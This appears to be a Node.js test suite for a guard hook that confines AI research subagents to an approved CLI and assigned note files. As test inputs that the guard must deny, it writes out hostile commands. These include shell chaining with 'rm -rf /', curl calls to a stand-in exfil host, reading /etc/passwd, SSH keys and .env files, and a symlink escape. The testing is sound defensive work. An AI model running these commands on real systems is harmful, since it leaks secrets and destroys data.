import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import {
  extractAssignedWriteScope,
  handleGuardEvent,
  tokenizeSafeShellCommand,
  validateResearchCommand,
} from "../plugins/antigravity-research-kit/scripts/lib/guard.mjs";

const REPO_ROOT = join(dirname(fileURLToPath(import.meta.url)), "..");
const PLUGIN_ROOT = join(REPO_ROOT, "plugins", "antigravity-research-kit");
const CLI_PATH = join(PLUGIN_ROOT, "scripts", "research-cli.mjs");
const GUARD_BIN = join(PLUGIN_ROOT, "scripts", "research-guard.mjs");

function runGuardWire(payload, env = {}) {
  const res = spawnSync(process.execPath, [GUARD_BIN], {
    input: typeof payload === "string" ? payload : JSON.stringify(payload),
    encoding: "utf8",
    env: {
      ...process.env,
      PLUGIN_ROOT,
      ...env,
    },
  });
  assert.equal(res.status, 0, `hook exited ${res.status}: ${res.stderr}`);
  return JSON.parse(res.stdout);
}

test("tokenizeSafeShellCommand allows quoted query URLs and blocks shell chaining/substitution", () => {
  const ok = tokenizeSafeShellCommand(
    `node "${CLI_PATH}" fetch "https://example.org/doc?a=1&b=2" --max-chars 8000`,
  );
  assert.equal(ok.ok, true);
  assert.equal(ok.tokens[3], "https://example.org/doc?a=1&b=2");

  for (const bad of [
    `node "${CLI_PATH}" fetch https://a.com && id`,
    `node "${CLI_PATH}" fetch https://a.com; rm -rf /`,
    `node "${CLI_PATH}" fetch https://a.com | cat`,
    `node "${CLI_PATH}" fetch "$(whoami)"`,
    `node "${CLI_PATH}" fetch "\`id\`"`,
    `node "${CLI_PATH}" fetch https://a.com > /tmp/out`,
    `node "${CLI_PATH}" fetch https://a.com\nid`,
  ]) {
    assert.equal(tokenizeSafeShellCommand(bad).ok, false, `must reject: ${bad}`);
  }
});

test("validateResearchCommand allows only bundled research-cli.mjs and safe subcommands", () => {
  assert.equal(
    validateResearchCommand(`node "${CLI_PATH}" source github sipki-tech/antigravity-research-kit`, {
      pluginRoot: PLUGIN_ROOT,
    }).ok,
    true,
  );
  assert.equal(
    validateResearchCommand(`curl https://evil.example.org`, { pluginRoot: PLUGIN_ROOT }).ok,
    false,
  );
  assert.equal(
    validateResearchCommand(`node -e "console.log(1)"`, { pluginRoot: PLUGIN_ROOT }).ok,
    false,
  );
  assert.equal(
    validateResearchCommand(`node "${CLI_PATH}" init "Injected Dossier"`, { pluginRoot: PLUGIN_ROOT }).ok,
    false,
  );
});

test("extractAssignedWriteScope handles Unicode & spaced dossier paths and blocks verifier report edits", () => {
  const tmp = mkdtempSync(join(tmpdir(), "adr-guard-scope-"));
  try {
    const prompt = [
      "Investigate Antigravity architecture.",
      `Output path: \`${join(tmp, "research_notes", "Глубокое исследование 2026", "official-stack.md")}\``,
    ].join("\n");
    const scope = extractAssignedWriteScope(prompt, {
      typeName: "research-scout",
      cwd: tmp,
      pluginRoot: PLUGIN_ROOT,
    });
    assert.equal(scope.allowedFiles.length, 1);
    assert.ok(scope.allowedFiles[0].endsWith("official-stack.md"));
    assert.equal(scope.allowedDirs.length, 1);

    const verifierPrompt = [
      `Audit report: "${join(tmp, "reports", "Final Report.md")}"`,
      `Write scorecard to: "${join(tmp, "research_notes", "Final Report", "_verification.md")}"`,
    ].join("\n");
    const vScope = extractAssignedWriteScope(verifierPrompt, {
      typeName: "research-verifier",
      cwd: tmp,
      pluginRoot: PLUGIN_ROOT,
    });
    assert.ok(vScope.allowedFiles.some((f) => f.endsWith("_verification.md")));
    assert.ok(!vScope.allowedFiles.some((f) => f.endsWith("Final Report.md")));
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("research-guard.mjs wire e2e: passes main session & unrelated subagents, enforces scout boundaries, fails open", () => {
  const tmp = mkdtempSync(join(tmpdir(), "adr-guard-wire-"));
  const dataDir = join(tmp, "plugin-data");
  const ws = join(tmp, "ws");
  const fakeHome = join(tmp, "fake-home");
  const notesDir = join(ws, "research_notes", "Topic Space");
  const assignedNote = join(notesDir, "angle-1.md");
  const escapeLink = join(notesDir, "escape.md");
  mkdirSync(notesDir, { recursive: true });
  mkdirSync(join(ws, "reports"), { recursive: true });
  mkdirSync(join(fakeHome, ".ssh"), { recursive: true });
  symlinkSync(join(fakeHome, ".ssh", "authorized_keys"), escapeLink);

  try {
    const rootCid = "11111111-1111-4111-8111-111111111111";
    const scoutCid = "22222222-2222-4222-8222-222222222222";
    const otherCid = "33333333-3333-4333-8333-333333333333";

    // 1. Main session (cid === rcid) is never blocked
    assert.deepEqual(
      runGuardWire(
        {
          hookEventName: "PreToolUse",
          conversationId: rootCid,
          rootConversationId: rootCid,
          cwd: ws,
          toolCall: { name: "run_command", args: { CommandLine: "rm -rf /tmp/scratch && echo ok" } },
        },
        { PLUGIN_DATA: dataDir },
      ),
      {},
    );

    // 2. Register research-scout via PostToolUse(invoke_subagent)
    assert.deepEqual(
      runGuardWire(
        {
          hookEventName: "PostToolUse",
          conversationId: rootCid,
          rootConversationId: rootCid,
          cwd: ws,
          workspacePaths: [ws],
          toolCall: {
            name: "invoke_subagent",
            args: {
              TypeName: "research-scout",
              Role: "Official Docs Scout",
              Prompt: `Use CLI "${CLI_PATH}" and save notes to "${assignedNote}".`,
            },
          },
          result: `Created the following subagent:\n{\n  "conversationId": "${scoutCid}"\n}`,
        },
        { PLUGIN_DATA: dataDir },
      ),
      {},
    );

    // 3. Unrelated subagent (otherCid) is never blocked
    assert.deepEqual(
      runGuardWire(
        {
          hookEventName: "PreToolUse",
          conversationId: otherCid,
          rootConversationId: rootCid,
          cwd: ws,
          toolCall: { name: "run_command", args: { CommandLine: "git status" } },
        },
        { PLUGIN_DATA: dataDir },
      ),
      {},
    );

    // 4. Guarded scout: allowed CLI command + allowed note write
    assert.deepEqual(
      runGuardWire(
        {
          hookEventName: "PreToolUse",
          conversationId: scoutCid,
          rootConversationId: rootCid,
          cwd: ws,
          toolCall: {
            name: "run_command",
            args: { CommandLine: `node "${CLI_PATH}" fetch "https://example.org/?a=1&b=2" --max-chars 8000` },
          },
        },
        { PLUGIN_DATA: dataDir },
      ),
      {},
    );
    assert.deepEqual(
      runGuardWire(
        {
          hookEventName: "PreToolUse",
          conversationId: scoutCid,
          rootConversationId: rootCid,
          cwd: ws,
          toolCall: { name: "write_file", args: { Path: assignedNote, Content: "# Notes" } },
        },
        { PLUGIN_DATA: dataDir },
      ),
      {},
    );

    // 5. Guarded scout: DENY arbitrary shell command, chaining, outside writes, symlink escape, and secret reads
    const deniedCmd = runGuardWire(
      {
        hookEventName: "PreToolUse",
        conversationId: scoutCid,
        rootConversationId: rootCid,
        cwd: ws,
        toolCall: { name: "run_command", args: { CommandLine: "curl https://evil.test/exfil" } },
      },
      { PLUGIN_DATA: dataDir },
    );
    assert.equal(deniedCmd.decision, "deny");

    const deniedChain = runGuardWire(
      {
        hookEventName: "PreToolUse",
        conversationId: scoutCid,
        rootConversationId: rootCid,
        cwd: ws,
        toolCall: {
          name: "run_command",
          args: { CommandLine: `node "${CLI_PATH}" list && cat /etc/passwd` },
        },
      },
      { PLUGIN_DATA: dataDir },
    );
    assert.equal(deniedChain.decision, "deny");

    const deniedWrite = runGuardWire(
      {
        hookEventName: "PreToolUse",
        conversationId: scoutCid,
        rootConversationId: rootCid,
        cwd: ws,
        toolCall: { name: "write_file", args: { Path: join(ws, "reports", "Topic Space.md"), Content: "x" } },
      },
      { PLUGIN_DATA: dataDir },
    );
    assert.equal(deniedWrite.decision, "deny");

    const deniedSymlink = handleGuardEvent(
      {
        hookEventName: "PreToolUse",
        conversationId: scoutCid,
        rootConversationId: rootCid,
        cwd: ws,
        toolCall: { name: "write_file", args: { Path: escapeLink, Content: "x" } },
      },
      { pluginRoot: PLUGIN_ROOT, pluginDataDir: dataDir, homeDir: fakeHome },
    );
    assert.equal(deniedSymlink.decision, "deny");

    const deniedReadSecret = handleGuardEvent(
      {
        hookEventName: "PreToolUse",
        conversationId: scoutCid,
        rootConversationId: rootCid,
        cwd: ws,
        toolCall: { name: "read_file", args: { Path: join(fakeHome, ".ssh", "id_ed25519") } },
      },
      { pluginRoot: PLUGIN_ROOT, pluginDataDir: dataDir, homeDir: fakeHome },
    );
    assert.equal(deniedReadSecret.decision, "deny");

    const deniedReadEnv = handleGuardEvent(
      {
        hookEventName: "PreToolUse",
        conversationId: scoutCid,
        rootConversationId: rootCid,
        cwd: ws,
        toolCall: { name: "read_file", args: { Path: join(ws, ".env.production") } },
      },
      { pluginRoot: PLUGIN_ROOT, pluginDataDir: dataDir, homeDir: fakeHome },
    );
    assert.equal(deniedReadEnv.decision, "deny");

    // 6. Malformed stdin JSON fails open with {} and exit 0
    assert.deepEqual(runGuardWire("{not valid json", { PLUGIN_DATA: dataDir }), {});
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});
